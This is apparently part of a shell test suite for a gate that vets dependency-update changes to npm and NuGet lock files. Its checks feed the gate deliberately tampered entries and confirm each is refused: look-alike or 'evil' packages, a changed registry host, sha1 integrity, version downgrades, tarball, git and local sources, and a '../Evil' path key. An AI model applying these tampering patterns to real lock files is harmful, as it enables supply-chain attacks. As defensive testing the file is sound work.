chk alias-entry "alias name removed so the entry re-binds to a look-alike package" lock \
  "$SW |= (del(.name) | .resolved = $(url string-width-cjs 4.2.3))"
chk version-not-semver "entry version that is not semver" lock "$LO.version = \"latest\""
chk registry-host "lock file resolved host changed" lock "$BUMP | $LO.resolved = \"https://registry.example.invalid/lodash/-/lodash-4.17.21.tgz\""
chk resolved-not-bound "resolved to another package" lock "$LO.resolved = $(url evil 1.0.0)"
chk integrity-not-sha512 "integrity weakened to sha1" lock "$BUMP | $LO.integrity = \"sha1-abc=\""
chk integrity-changed "integrity changed with the version kept" lock "$LO.integrity = \"$I2\""
chk version-downgrade "lock entry moved to an older version" lock "$LO |= (.version = \"4.17.19\" | .resolved = $(url lodash 4.17.19))"
chk version-not-comparable "lock entry moved to a suffix of another shape" lock \
  "$LO |= (.version = \"4.17.20-rc.1\" | .resolved = $(url lodash 4.17.20-rc.1) | .integrity = \"$I2\")"
chk dependency-spec-not-a-range "entry dependencies that are not an object" lock "$SW.dependencies = \"x\""
chk dependency-spec-not-a-range "entry dependency that is not a string" lock "$SW.dependencies[\"emoji-regex\"] = 8"
chk non-registry-source "entry dependency from a workspace protocol" lock "$SW.dependencies[\"emoji-regex\"] = \"workspace:*\""
chk tarball-source "entry dependency on a tarball URL" lock "$SW.dependencies[\"emoji-regex\"] = \"https://example.invalid/e.tgz\""
chk local-source "entry dependency on a local path" lock "$SW.dependencies[\"emoji-regex\"] = \"../emoji\""
chk git-source "entry dependency on a GitHub shorthand" lock "$SW.dependencies[\"emoji-regex\"] = \"user/emoji\""
chk older-copy-added "new nested copy older than every copy the base had" lock \
  ".packages[\"node_modules/js-yaml/node_modules/lodash\"] = {version: \"4.17.4\", resolved: $(url lodash 4.17.4), integrity: \"$I2\"}"
chk older-copy-added "new nested copy whose version cannot be ordered against the base copy" lock \
  ".packages[\"node_modules/js-yaml/node_modules/lodash\"] = {version: \"4.17.20-0\", resolved: $(url lodash 4.17.20-0), integrity: \"$I2\"}"
mk lock-pre ".packages[\"node_modules/js-yaml/node_modules/lodash\"] = {version: \"4.17.20-0\", resolved: $(url lodash 4.17.20-0), integrity: \"$I2\"}" "$LOCK"
gate "copy removed whose version cannot be ordered against the one left" removed-entry-downgrade "$UI" "$UIL" "$V/lock-pre.json" "$LOCK"
mk lock-two ".packages[\"node_modules/js-yaml/node_modules/lodash\"] = {version: \"4.17.21\", resolved: $(url lodash 4.17.21), integrity: \"$I1\"}" "$LOCK"
gate "copy removed so only an older copy remains" removed-entry-downgrade "$UI" "$UIL" "$V/lock-two.json" "$LOCK"
mk lock-arr "$LO = []" "$LOCK"
gate "base entry that is not an object (jq error)" json-unparseable "$UI" "$UIL" "$V/lock-arr.json" "$LOCK"

echo "--- 3c. npm lock top level"
chk unexpected-lock-entry "root entry removed" lock 'del(.packages[""])'
chk lock-version-unsupported "lockfileVersion changed" lock '.lockfileVersion = 2'
chk lock-top-level-changed "top-level lock field changed" lock '.requires = false'
chk version-not-semver "project version that is not semver" lock '.version = "next" | .packages[""].version = "next"'
chk lock-top-level-changed "root version moved alone" lock '.packages[""].version = "2.0.0"'
chk version-downgrade "project version lowered" lock '.version = "0.9.0" | .packages[""].version = "0.9.0"'
chk manifest-field-changed "root entry field changed" lock '.packages[""].license = "MIT"'

echo "--- 3d. NuGet lock"
chk unexpected-lock-entry "NuGet entry that is not an object" nu "$STJ = \"x\""
chk lock-field-unknown "NuGet entry gains an unknown field" nu "$STJ.url = \"https://example.invalid/x.nupkg\""
chk unexpected-lock-entry "NuGet entry turned into a project reference" nu "$STJ.type = \"Project\""
chk unexpected-lock-entry "NuGet entry type changed between allowed types" nu "$STJ.type = \"Transitive\""
chk version-not-semver "NuGet version that is not a version" nu "$STJ.resolved = \"latest\""
chk integrity-not-sha512 "NuGet content hash that is not SHA-512" nu "$STJ |= (.resolved = \"10.0.1\" | .contentHash = \"abc\")"
chk integrity-changed "NuGet content hash changed with the version kept" nu "$STJ.contentHash = \"$H2\""
chk version-downgrade "NuGet lock moved to an older version" nu "$STJ.resolved = \"9.0.0\""
chk non-registry-source "NuGet range that is a URL" nu "$STJ.requested = \"https://example.invalid/x\""
chk unexpected-lock-entry "NuGet dependencies that are not an object" nu '.dependencies = []'
chk lock-top-level-changed "NuGet lock version changed" nu '.version = 2'
chk unexpected-lock-entry "NuGet framework that is not an object" nu '.dependencies["net8.0"] = []'
chk lock-entry-key "NuGet package key with a path" nu ".dependencies[\"net8.0\"][\"../Evil\"] = $STJ"

echo "--- 3e. fetch and parse"
DROP_HEAD=1 gate "head copy not served (over the contents API size limit)" json-not-fetched "$UI" "$UIL" "$LOCK" "$V/lock-ok.json"
printf 'not json\n' >"$V/bad.json"; printf '{}\n{}\n' >"$V/two.json"
for c in "bad:does not parse" "two:holds two documents"; do
  got="$(json_doc_label npmlock "$LOCK" "$V/${c%%:*}.json")"
  if [ "$got" = json-duplicate-key-or-unparseable ]; then ok "a document that ${c#*:} is refused"; else bad "a document that ${c#*:}: got '$got'"; fi
done
got="$(json_doc_label other "$PKG" "$PKG")"
if [ "$got" = json-kind-unknown ]; then ok "a JSON file of no known kind is refused"; else bad "JSON file of no known kind: got '$got'"; fi
helper="$(extract require_manifest_only)"
if grep -q 'fetch_json_docs ' <<<"$helper" && grep -q 'label="$(json_docs_diff ' <<<"$helper" \
  && grep -qF 'contents/${path}?ref=${ref}' <<<"$(extract fetch_json_docs)" && grep -qF '.sha == $want' <<<"$(extract fetch_json_docs)"; then
  ok "require_manifest_only compares JSON files read by commit SHA, the head copy pinned to its blob"
else bad "require_manifest_only no longer runs the parsed JSON comparison on SHA-pinned contents"; fi

if [ "$FAILS" -gt 0 ]; then echo "+++ $FAILS check(s) failed" >&2; exit 1; fi
echo "--- all checks passed"
